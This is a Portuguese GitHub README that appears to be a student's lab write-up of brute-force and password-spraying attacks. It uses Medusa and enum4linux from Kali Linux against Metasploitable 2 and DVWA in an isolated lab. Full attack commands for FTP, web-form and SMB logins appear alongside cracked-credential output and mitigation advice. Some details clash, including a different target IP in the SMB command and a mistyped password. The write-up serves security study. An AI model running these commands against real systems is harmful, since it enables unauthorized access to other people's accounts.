# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 📋 Sobre o Projeto

Breve descrição do objetivo do desafio: simular ataques de força bruta em ambiente controlado (Metasploitable 2 e DVWA), usando o Kali Linux e a ferramenta Medusa, para fins de estudo e conscientização sobre segurança.

> ⚠️ **Aviso**: Todos os testes foram realizados em ambiente de laboratório isolado (rede host-only), contra máquinas intencionalmente vulneráveis (Metasploitable 2 / DVWA). Nenhum sistema de terceiros foi atacado.

---

## 🎯 Objetivos de Aprendizagem

- [x] Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- [x] Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado
- [x] Documentar processos técnicos de forma clara e estruturada
- [x] Reconhecer vulnerabilidades comuns e propor medidas de mitigação
- [x] Utilizar o GitHub como portfólio técnico

---

## 🖥️ Ambiente de Laboratório

| Máquina | Função | Sistema | IP |
|---|---|---|---|
| Kali Linux | Atacante | _preencher_ | _preencher_ |
| Metasploitable 2 | Alvo | _preencher_ | 192.168.1.106 |

**Configuração de rede:** _descrever a rede host-only/interna usada no VirtualBox_

---

## 📁 Criação de Wordlists

### Arquivo de usuários (`users.txt`)

```bash
echo -e "user\nadmin\nadmin\nroot" > users.txt
```

### Arquivo de senhas (`pass.txt`)

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > pass.txt
```

---

## 🔑 Ataque 1 — Força Bruta em FTP

### Comando utilizado

```bash
medusa 192.168.1.106 -U users.txt -P pass.txt -M ftp -t 6
```

### Resultado

```bash
ACCOUNT FOUND user: msfadmin | pass: msfadmin [sucess]
```

### Observações

_Houve sucesso, descobrindo usuario e senha do ftp, com aproximadamente 5 minutos._

---

## 🌐 Ataque 2 — Força Bruta em Formulário Web (DVWA)

### Comando utilizado

```bash
medusa -h 192.168.1.106 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

### Resultado

```
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: password (1 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: msfadmin Password: password [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: msfadmin (1 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: user Password: msfadmin [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: 123456 (2 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: msfadmin Password: 123456 [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (1 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: admin Password: qwerty [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: password (2 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: admin Password: password [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: root (4 of 4, 6 complete) Password: 123456 (1 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: root Password: 123456 [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: root (4 of 4, 7 complete) Password: password (2 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: root Password: password [SUCCESS]
2026-12-25 09:36:27 ACCOUNT CHECK: [http] Host: 192.168.1.106 (1 of 1, 0 complete) User: admin (3 of 4, 8 complete) Password: 123456 (3 of 4 complete)
2026-12-25 09:36:27 ACCOUNT FOUND: [http] Host: 192.168.1.106 User: admin Password: 123456 [SUCCESS]
```

### Observações

_Resultado foi aprovado manualmente no DVWA, contando com senhas e usuários pouco seguros.

---

## 🧑‍🤝‍🧑 Ataque 3 — Password Spraying em SMB com Enumeração de Usuários

### Enumeração de usuários

```bash
enum4linux -a 192.168.1.106 | tee enumeracao.txt
```

### Comando de password spraying

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Resultado

```
ACCOUNT FOUND: user: msfadmin | pass: msfamdin [Acess Allowed]
```

### Observações

_ Brute force testa muitas senhas contra um único usuário, o que rapidamente ativa bloqueios de conta por excesso de tentativas. Password spraying faz o contrário: testa uma única senha contra vários usuários, com intervalo entre as tentativas, mantendo cada conta sempre abaixo do limite de erros que dispara o lockout.(por isso passa mais despercebido e evita bloqueios).

---

## ✅ Validação de Acessos

_Os acessos foram confirmados pelo acesso manual.

---

## 🛡️ Recomendações de Mitigação

- [x] Política de senhas fortes e únicas
- [x] Bloqueio de conta após N tentativas (rate limiting / lockout)
- [x] Autenticação multifator (MFA)
- [x] Monitoramento e alertas de tentativas de login (SIEM/logs)
- [x] Desabilitar enumeração de usuários (SMB null sessions, mensagens de erro genéricas)
- [x] CAPTCHA em formulários de login web
---

## 📸 Evidências

Capturas de tela organizadas na pasta [`/images`](./images).

---

## 📚 Referências

- Documentação do Medusa
- Documentação do DVWA
- _adicionar outras fontes consultadas_

